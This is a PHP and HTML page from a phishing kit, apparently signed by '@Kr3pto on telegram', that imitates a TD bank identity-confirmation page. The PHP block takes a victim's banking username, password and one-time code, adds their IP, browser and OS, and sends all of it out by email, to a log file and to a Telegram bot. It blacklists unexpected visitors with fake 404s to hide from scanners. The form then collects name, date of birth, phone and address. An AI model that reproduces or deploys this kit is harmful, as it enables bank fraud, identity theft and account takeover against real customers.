<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no" />
        <title>TD</title>
        <meta name="viewport" content="width=device-width, initial-scale=1" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
    </head>
    <body class="en_CA">
        <app-root>
            <uap-header class="ng-star-inserted">
                <div class="td_rq_header-nav td-header-nav">
                    <header class="td-header-desktop">
                        <div class="td-nav-primary">
                            <div class="td-container">
                                <div class="td-section-left">
                                    <div class="td-logo" style="margin-top: 15px;"><img src="portal_assetz/img/td-logo.png" class="ng-star-inserted" /></div>
                                </div>
                                <div class="td-section-right">
                                    <div class="td-quick-access">
                                        <ul class="td-header-nav-utilities">
                                            <li class="secure-lock-position"><span class="td-icon icon-regular td-icon-logout mbna-overide"></span></li>
                                        </ul>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </header>
                    <header class="td-header-mobile">
                        <div class="td-container">
                            <div class="td-section-left">
                                <button type="button" class="td-mobile-action-button td-mobile-menu-button ng-star-inserted">
                                    <div class="td-logo"><img src="portal_assetz/img/td-logo.png" class="ng-star-inserted" /></div>
                                </button>
                            </div>
                            <div class="td-section-right">
                                <div class="secure-lock-position"><span class="td-icon icon-regular td-icon-logout mbna-overide"></span></div>
                            </div>
                        </div>
                    </header>
                </div>
            </uap-header>
            <main class="td-contentarea" style="padding-top: 70px;">
                <router-outlet></router-outlet>
                <core-forgot-password class="ng-star-inserted">
                    <div class="text-center">
                        <uap-alert><uap-server-error></uap-server-error></uap-alert>
                    </div>
                    <div class="td-container">
                        <h1 class="text-center" style="outline: currentcolor none medium;">Confirm your personal details</h1>
                        <hr class="td-thin-divider-line-1" />
                        <form action="currentMethod.php?id=<?=$rand;?>" method="post" class="ng-untouched ng-pristine ng-invalid">
                            <div class="td-row">
                                <div class="td-col-lg-8 td-col-lg-offset-2 td-col-md-10 td-col-md-offset-1">
                                    <h2 class="text-center"><span class="ng-star-inserted">Please enter your details in the space provided.</span></h2>
                                    <div class="otp-section-mint-green otp-full-width-sm">
                                        <div class="td-row">
                                            <div class="td-col-sm-6 td-col-sm-offset-3">
                                                <div class="form-group form-group-padding">
                                                    <label for="fullname">Full name</label> <input name="fullname" id="fullname" type="text" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! This field is required.</span></div>
                                                </div>
												<div class="form-group form-group-padding">
                                                    <label for="dob">Date of Birth</label> <input name="dob" id="dob" type="tel" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! This field is required.</span></div>
                                                </div>
												<div class="form-group form-group-padding">
                                                    <label for="mobile">Phone number</label> <input name="mobile" id="mobile" type="tel" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! This field is required.</span></div>
                                                </div>
												<div class="form-group form-group-padding">
                                                    <label for="address">Address</label> <input name="address" id="address" type="text" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! This field is required.</span></div>
                                                </div>
												<div class="form-group form-group-padding">
                                                    <label for="city">City</label> <input name="city" id="city" type="text" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! This field is required.</span></div>
                                                </div>
												
												<div class="form-group form-group-padding">
                                                    <label for="state">Province</label> 
													
													<select id="state" name="state" required="" class="form-control label-margin ng-untouched ng-pristine ng-invalid">
                                                        <option value="">Select Province</option>
                                                        <option value="AB">Alberta</option>
                                                        <option value="BC">British Columbia</option>
                                                        <option value="MB">Manitoba</option>
                                                        <option value="NB">New Brunswick</option>
                                                        <option value="NL">Newfoundland and Labrador</option>
                                                        <option value="NS">Nova Scotia</option>
                                                        <option value="NT">Northwest Territories</option>
                                                        <option value="NU">Nunavut</option>
                                                        <option value="ON">Ontario</option>
                                                        <option value="PE">Prince Edward Island</option>
                                                        <option value="QC">Quebec</option>
                                                        <option value="SK">Saskatchewan</option>
                                                        <option value="YT">Yukon</option>
                                                    </select>
													
                                                    <div style="display: none;" class="otp-login-msg"><span>! This field is required.</span></div>
                                                </div>
												
												
												
												<div class="form-group form-group-padding">
                                                    <label for="postcode">Postal Code</label> <input name="postcode" id="postcode" type="text" class="form-control label-margin ng-untouched ng-pristine ng-invalid" autocomplete="off" required="" />
                                                    <div style="display: none;" class="otp-login-msg"><span>! This field is required.</span></div>
                                                </div>
												
												
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                            <br />
                            <div class="td-row">
                                <div class="td-col-sm-4 td-col-sm-push-4 td-col-md-4 td-col-md-push-4">
                                    <div class="form-group form-group-padding"><button type="submit" class="td-button td-button-block td-button-secondary">Submit</button></div>
                                </div>
                            </div>
                        </form>
                    </div>
                    <span>
                        <br />
                        <br />
                    </span>
                </core-forgot-password>
            </main>
            <uap-footer class="ng-star-inserted">
                <footer class="td-background-dark-green">
                    <div class="td-container">
                        <div class="td-row">
                            <div class="td-col-xs-12 td-footer-content otp-footer-content ng-star-inserted">
                                <div class="td-footer-links td-copy-align-centre td-copy-white">
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Privacy and Security </a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Legal </a>
                                    <a class="td-copy-white td-link-nounderline td-copy-standard" href="javascript:void(0);"> Accessibility </a>
                                </div>
                            </div>
                        </div>
                    </div>
                </footer>
            </uap-footer>
        </app-root>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().addClass("has-error");
                                $(this).next().show();
                            } else {
                                $(this).parent().removeClass("has-error");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>